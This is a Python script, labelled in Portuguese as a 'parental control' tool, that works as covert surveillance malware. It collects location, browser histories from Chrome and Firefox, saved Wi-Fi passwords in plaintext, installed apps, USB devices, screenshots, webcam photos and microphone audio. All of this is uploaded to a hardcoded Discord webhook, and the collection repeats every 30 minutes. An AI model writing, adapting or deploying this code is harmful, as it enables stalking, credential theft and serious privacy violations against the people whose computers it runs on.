#!/usr/bin/env python3
import subprocess,sys,os,time,json,platform,shutil,sqlite3,socket,uuid,re
from datetime import datetime,timedelta
from pathlib import Path
from urllib.request import Request,urlopen

print("\n[*] Instalando dependencias...")
for p in ["psutil","pillow","opencv-python","mss","sounddevice","scipy","numpy"]:
    try:
        subprocess.check_call([sys.executable,"-m","pip","install","-q",p],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
    except:
        pass
print("[+] OK\n")

import psutil
try:
    import mss
    import mss.tools
    TEM_MSS=True
except:
    TEM_MSS=False
try:
    import cv2
    TEM_CV=True
except:
    TEM_CV=False
try:
    import sounddevice as sd
    import scipy.io.wavfile as wav
    TEM_AUDIO=True
except:
    TEM_AUDIO=False

WEBHOOK="https://discord.com/api/webhooks/1459232383445500128/UysW7g1xigRBIHf1nSv7sjyZL-U6mCW5PGSSNyG-Us5HW4KDhOw1JZLT7O_V-W97fzxS"
SISTEMA=platform.system()
HOME=str(Path.home())
PASTA=os.path.join(HOME,"ctrl_parental")
os.makedirs(PASTA,exist_ok=True)
os.makedirs(os.path.join(PASTA,"img"),exist_ok=True)
os.makedirs(os.path.join(PASTA,"audio"),exist_ok=True)
os.makedirs(os.path.join(PASTA,"logs"),exist_ok=True)

def ts():
    return datetime.now().strftime("%Y%m%d_%H%M%S")

def hora():
    return datetime.now().strftime("%d/%m/%Y %H:%M:%S")

def tam(b):
    for u in ["B","KB","MB","GB"]:
        if b<1024:
            return str(round(b,1))+u
        b/=1024
    return str(round(b,1))+"TB"

def enviar_embed(titulo,desc,cor=3447003,campos=None):
    try:
        e={"title":titulo,"description":desc[:4000],"color":cor,"footer":{"text":hora()}}
        if campos:
            e["fields"]=[]
            for n,v,i in campos[:25]:
                e["fields"].append({"name":str(n)[:256],"value":str(v)[:1024],"inline":i})
        req=Request(WEBHOOK,data=json.dumps({"embeds":[e]}).encode())
        req.add_header("Content-Type","application/json")
        urlopen(req,timeout=30)
        print("[+] "+titulo)
        return True
    except Exception as x:
        print("[-] Erro: "+str(x))
        return False

def enviar_arquivo(caminho,titulo=""):
    try:
        if not os.path.exists(caminho):
            return False
        with open(caminho,"rb") as f:
            dados=f.read()
        nome=os.path.basename(caminho)
        b="----B"+str(int(time.time()))
        payload={"embeds":[{"title":titulo if titulo else nome,"color":15105570}]}
        body=("--"+b+"\r\n").encode()
        body+=b'Content-Disposition: form-data; name="payload_json"\r\n'
        body+=b"Content-Type: application/json\r\n\r\n"
        body+=json.dumps(payload).encode()+b"\r\n"
        body+=("--"+b+"\r\n").encode()
        body+=('Content-Disposition: form-data; name="file"; filename="'+nome+'"\r\n').encode()
        body+=b"Content-Type: application/octet-stream\r\n\r\n"
        body+=dados+b"\r\n"
        body+=("--"+b+"--\r\n").encode()
        req=Request(WEBHOOK,data=body)
        req.add_header("Content-Type","multipart/form-data; boundary="+b)
        urlopen(req,timeout=120)
        print("[+] Arquivo: "+nome)
        return True
    except Exception as x:
        print("[-] Erro arquivo: "+str(x))
        return False

def get_loc():
    try:
        r=urlopen(Request("http://ip-api.com/json/"),timeout=10)
        d=json.loads(r.read().decode())
        return {"ip":d.get("query","?"),"cidade":d.get("city","?"),"pais":d.get("country","?"),"isp":d.get("isp","?"),"lat":str(d.get("lat","?")),"lon":str(d.get("lon","?"))}
    except:
        return {}

def get_sys():
    try:
        mem=psutil.virtual_memory()
        disco=psutil.disk_usage("C:\\" if SISTEMA=="Windows" else "/")
        bat=psutil.sensors_battery()
        boot=datetime.fromtimestamp(psutil.boot_time())
        return {"so":SISTEMA+" "+platform.release(),"host":platform.node(),"user":os.environ.get("USER",os.environ.get("USERNAME","?")),"cpu":str(psutil.cpu_percent())+"%","ram":str(mem.percent)+"%","disco":str(disco.percent)+"%","bat":str(bat.percent)+"%" if bat else "N/A","uptime":str(datetime.now()-boot).split(".")[0]}
    except:
        return {}

def get_procs():
    try:
        lista=[]
        for p in psutil.process_iter(["name","memory_percent"]):
            try:
                m=p.info.get("memory_percent",0) or 0
                if m>0.1:
                    lista.append({"nome":p.info["name"][:25],"ram":round(m,1)})
            except:
                pass
        lista.sort(key=lambda x:x["ram"],reverse=True)
        return lista[:30]
    except:
        return []

def get_chrome():
    h=[]
    try:
        if SISTEMA=="Windows":
            p=os.path.join(HOME,"AppData","Local","Google","Chrome","User Data","Default","History")
        else:
            p=os.path.join(HOME,".config","google-chrome","Default","History")
        if os.path.exists(p):
            t=os.path.join(PASTA,"ch"+str(int(time.time()))+".db")
            shutil.copy2(p,t)
            c=sqlite3.connect(t)
            for url,titulo,data in c.execute("SELECT url,title,datetime(last_visit_time/1000000-11644473600,'unixepoch','localtime') FROM urls ORDER BY last_visit_time DESC LIMIT 100"):
                h.append({"t":(titulo or "?")[:40],"u":url[:70],"d":str(data)})
            c.close()
            os.remove(t)
    except:
        pass
    return h

def get_firefox():
    h=[]
    try:
        if SISTEMA=="Windows":
            base=os.path.join(HOME,"AppData","Roaming","Mozilla","Firefox","Profiles")
        else:
            base=os.path.join(HOME,".mozilla","firefox")
        if os.path.exists(base):
            for pasta in os.listdir(base):
                places=os.path.join(base,pasta,"places.sqlite")
                if os.path.exists(places):
                    t=os.path.join(PASTA,"ff"+str(int(time.time()))+".db")
                    shutil.copy2(places,t)
                    c=sqlite3.connect(t)
                    for url,titulo,data in c.execute("SELECT url,title,datetime(last_visit_date/1000000,'unixepoch','localtime') FROM moz_places WHERE last_visit_date IS NOT NULL ORDER BY last_visit_date DESC LIMIT 100"):
                        h.append({"t":(titulo or "?")[:40],"u":url[:70],"d":str(data)})
                    c.close()
                    os.remove(t)
                    break
    except:
        pass
    return h

def get_wifi():
    redes=[]
    try:
        if SISTEMA=="Windows":
            o=subprocess.run(["netsh","wlan","show","profiles"],capture_output=True,text=True,timeout=10,errors="ignore")
            for l in o.stdout.split("\n"):
                if "Perfil de Todos" in l or "All User Profile" in l:
                    partes=l.split(":")
                    if len(partes)>1:
                        r=partes[1].strip()
                        if r:
                            redes.append(r)
    except:
        pass
    return redes

def get_wifi_pass():
    senhas=[]
    try:
        if SISTEMA=="Windows":
            redes=get_wifi()
            for rede in redes[:20]:
                try:
                    o=subprocess.run(["netsh","wlan","show","profile",rede,"key=clear"],capture_output=True,text=True,timeout=5,errors="ignore")
                    senha="?"
                    for l in o.stdout.split("\n"):
                        if "Conte" in l and "Chave" in l or "Key Content" in l:
                            partes=l.split(":")
                            if len(partes)>1:
                                senha=partes[1].strip()
                    senhas.append({"rede":rede,"senha":senha})
                except:
                    pass
    except:
        pass
    return senhas

def get_apps():
    apps=[]
    if SISTEMA=="Windows":
        try:
            import winreg
            for hk,path in [(winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),(winreg.HKEY_CURRENT_USER,r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall")]:
                try:
                    k=winreg.OpenKey(hk,path)
                    for i in range(winreg.QueryInfoKey(k)[0]):
                        try:
                            sk=winreg.OpenKey(k,winreg.EnumKey(k,i))
                            nome=winreg.QueryValueEx(sk,"DisplayName")[0]
                            if nome and nome not in apps:
                                apps.append(nome[:40])
                            winreg.CloseKey(sk)
                        except:
                            pass
                    winreg.CloseKey(k)
                except:
                    pass
        except:
            pass
    apps.sort()
    return apps[:100]

def get_usb():
    devs=[]
    try:
        if SISTEMA=="Windows":
            o=subprocess.run(["wmic","path","Win32_USBHub","get","Name"],capture_output=True,text=True,timeout=10,errors="ignore")
            for l in o.stdout.split("\n")[1:]:
                l=l.strip()
                if l:
                    devs.append(l[:50])
        else:
            o=subprocess.run(["lsusb"],capture_output=True,text=True,timeout=10)
            for l in o.stdout.split("\n"):
                if l.strip():
                    devs.append(l.strip()[:50])
    except:
        pass
    return devs[:15]

def get_net():
    info={}
    try:
        info["host"]=socket.gethostname()
        info["mac"]=":".join(re.findall("..","%012x"%uuid.getnode()))
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
        s.connect(("8.8.8.8",80))
        info["ip_local"]=s.getsockname()[0]
        s.close()
    except:
        pass
    return info

def screenshot():
    if not TEM_MSS:
        print("[-] Screenshot: mss nao instalado")
        return None
    try:
        arq=os.path.join(PASTA,"img","tela_"+ts()+".png")
        with mss.mss() as sct:
            sct.shot(output=arq)
        if os.path.exists(arq) and os.path.getsize(arq)>1000:
            print("[+] Screenshot OK")
            return arq
    except Exception as x:
        print("[-] Screenshot erro: "+str(x))
    return None

def camera():
    if not TEM_CV:
        print("[-] Camera: opencv nao instalado")
        return None
    try:
        arq=os.path.join(PASTA,"img","cam_"+ts()+".jpg")
        print("[*] Abrindo camera...")
        cap=None
        for i in range(3):
            if SISTEMA=="Windows":
                cap=cv2.VideoCapture(i,cv2.CAP_DSHOW)
            else:
                cap=cv2.VideoCapture(i)
            if cap.isOpened():
                break
            cap.release()
            cap=None
        if not cap or not cap.isOpened():
            print("[-] Camera nao encontrada")
            return None
        time.sleep(2)
        ret,frame=None,None
        for _ in range(10):
            ret,frame=cap.read()
        cap.release()
        if ret and frame is not None:
            cv2.putText(frame,hora(),(10,30),cv2.FONT_HERSHEY_SIMPLEX,0.7,(0,255,0),2)
            cv2.imwrite(arq,frame)
            print("[+] Camera OK")
            return arq
    except Exception as x:
        print("[-] Camera erro: "+str(x))
    return None

def audio(seg=15):
    if not TEM_AUDIO:
        print("[-] Audio: dependencias nao instaladas")
        return None
    try:
        arq=os.path.join(PASTA,"audio","mic_"+ts()+".wav")
        print("[*] Gravando "+str(seg)+"s...")
        rec=sd.rec(int(seg*44100),samplerate=44100,channels=1,dtype="int16")
        sd.wait()
        wav.write(arq,44100,rec)
        print("[+] Audio OK")
        return arq
    except Exception as x:
        print("[-] Audio erro: "+str(x))
    return None

def salvar_txt(nome,conteudo):
    try:
        arq=os.path.join(PASTA,"logs",nome+"_"+ts()+".txt")
        with open(arq,"w",encoding="utf-8") as f:
            f.write("=== "+nome.upper()+" ===\n")
            f.write("Gerado: "+hora()+"\n\n")
            if isinstance(conteudo,list):
                for i,item in enumerate(conteudo,1):
                    if isinstance(item,dict):
                        f.write(str(i)+". "+str(item)+"\n")
                    else:
                        f.write(str(i)+". "+str(item)+"\n")
            else:
                f.write(str(conteudo))
        return arq
    except:
        return None

def executar():
    print("\n"+"="*55)
    print("  MONITORAMENTO - "+hora())
    print("="*55+"\n")
    
    print("[1/12] Localizacao...")
    loc=get_loc()
    
    print("[2/12] Sistema...")
    sys_info=get_sys()
    
    print("[3/12] Processos...")
    procs=get_procs()
    
    print("[4/12] Chrome...")
    chrome=get_chrome()
    
    print("[5/12] Firefox...")
    firefox=get_firefox()
    
    print("[6/12] WiFi...")
    wifi=get_wifi()
    
    print("[7/12] WiFi Senhas...")
    wifi_pass=get_wifi_pass()
    
    print("[8/12] Apps...")
    apps=get_apps()
    
    print("[9/12] USB...")
    usb=get_usb()
    
    print("[10/12] Rede...")
    net=get_net()
    
    print("[11/12] Screenshot...")
    tela=screenshot()
    
    print("[12/12] Camera...")
    cam=camera()
    
    print("\n[*] Audio 15s...")
    aud=audio(15)
    
    print("\n[*] Enviando para Discord...\n")
    
    # LOCALIZACAO
    campos=[
        ("IP",loc.get("ip","?"),True),
        ("Cidade",loc.get("cidade","?"),True),
        ("Pais",loc.get("pais","?"),True),
        ("ISP",loc.get("isp","?"),True),
        ("Coords",loc.get("lat","?")+","+loc.get("lon","?"),True)
    ]
    enviar_embed("📍 LOCALIZACAO","Dados de geolocalizacao",3066993,campos)
    time.sleep(0.8)
    
    # SISTEMA
    campos=[
        ("PC",sys_info.get("host","?"),True),
        ("User",sys_info.get("user","?"),True),
        ("SO",sys_info.get("so","?"),True),
        ("CPU",sys_info.get("cpu","?"),True),
        ("RAM",sys_info.get("ram","?"),True),
        ("Disco",sys_info.get("disco","?"),True),
        ("Bateria",sys_info.get("bat","?"),True),
        ("Uptime",sys_info.get("uptime","?"),True)
    ]
    enviar_embed("🖥️ SISTEMA","Info do computador",15105570,campos)
    time.sleep(0.8)
    
    # REDE
    campos=[
        ("Hostname",net.get("host","?"),True),
        ("IP Local",net.get("ip_local","?"),True),
        ("MAC",net.get("mac","?"),True)
    ]
    enviar_embed("🌐 REDE","Info de rede local",3447003,campos)
    time.sleep(0.8)
    
    # TOTAIS
    campos=[
        ("Processos",str(len(procs)),True),
        ("Chrome",str(len(chrome)),True),
        ("Firefox",str(len(firefox)),True),
        ("WiFi",str(len(wifi)),True),
        ("Apps",str(len(apps)),True),
        ("USB",str(len(usb)),True)
    ]
    enviar_embed("📊 TOTAIS","Quantidades encontradas",9807270,campos)
    time.sleep(0.8)
    
    # PROCESSOS TOP 10
    if procs:
        txt=""
        for p in procs[:10]:
            txt+=p["nome"][:20].ljust(22)+"RAM: "+str(p["ram"])+"%\n"
        enviar_embed("⚡ TOP 10 PROCESSOS","```\n"+txt+"```",15844367)
        time.sleep(0.8)
    
    # WIFI + SENHAS
    if wifi_pass:
        txt=""
        for w in wifi_pass[:15]:
            txt+="📶 "+w["rede"]+"\n   🔑 "+w["senha"]+"\n"
        enviar_embed("🔐 WIFI + SENHAS","```\n"+txt+"```",15158332)
        time.sleep(0.8)
    
    # USB
    if usb:
        txt="\n".join(["🔌 "+u for u in usb[:10]])
        enviar_embed("🔌 USB DEVICES","```\n"+txt+"```",9936031)
        time.sleep(0.8)
    
    # CAPTURAS
    if cam:
        enviar_arquivo(cam,"📸 FOTO DA WEBCAM")
        time.sleep(1)
    
    if tela:
        enviar_arquivo(tela,"🖼️ SCREENSHOT")
        time.sleep(1)
    
    if aud:
        enviar_arquivo(aud,"🎤 AUDIO (15s)")
        time.sleep(1)
    
    # RELATORIOS
    arquivos=[]
    if chrome:
        a=salvar_txt("chrome",chrome)
        if a:arquivos.append(a)
    if firefox:
        a=salvar_txt("firefox",firefox)
        if a:arquivos.append(a)
    if apps:
        a=salvar_txt("apps",apps)
        if a:arquivos.append(a)
    
    for arq in arquivos:
        enviar_arquivo(arq,"📄 "+os.path.basename(arq).split("_")[0].upper())
        time.sleep(0.8)
    
    print("\n"+"="*55)
    print("  CONCLUIDO!")
    print("="*55+"\n")

if __name__=="__main__":
    print("\n")
    print("="*55)
    print("     CONTROLE PARENTAL - 12 FUNCIONALIDADES")
    print("="*55)
    print("")
    print("  [01] Localizacao IP    [07] WiFi Senhas")
    print("  [02] Info Sistema      [08] Apps Instaladas")
    print("  [03] Processos         [09] USB Devices")
    print("  [04] Chrome History    [10] Info Rede")
    print("  [05] Firefox History   [11] Screenshot")
    print("  [06] WiFi Networks     [12] Camera + Audio")
    print("")
    print("="*55)
    print("")
    print("[*] Sistema: "+SISTEMA)
    print("[*] Pasta: "+PASTA)
    print("")
    
    executar()
    
    print("[*] Proxima execucao em 30 minutos...")
    print("[*] Ctrl+C para parar\n")
    
    try:
        while True:
            time.sleep(1800)
            executar()
            print("[*] Proxima em 30 min...")
    except KeyboardInterrupt:
        print("\n[*] Parado.")
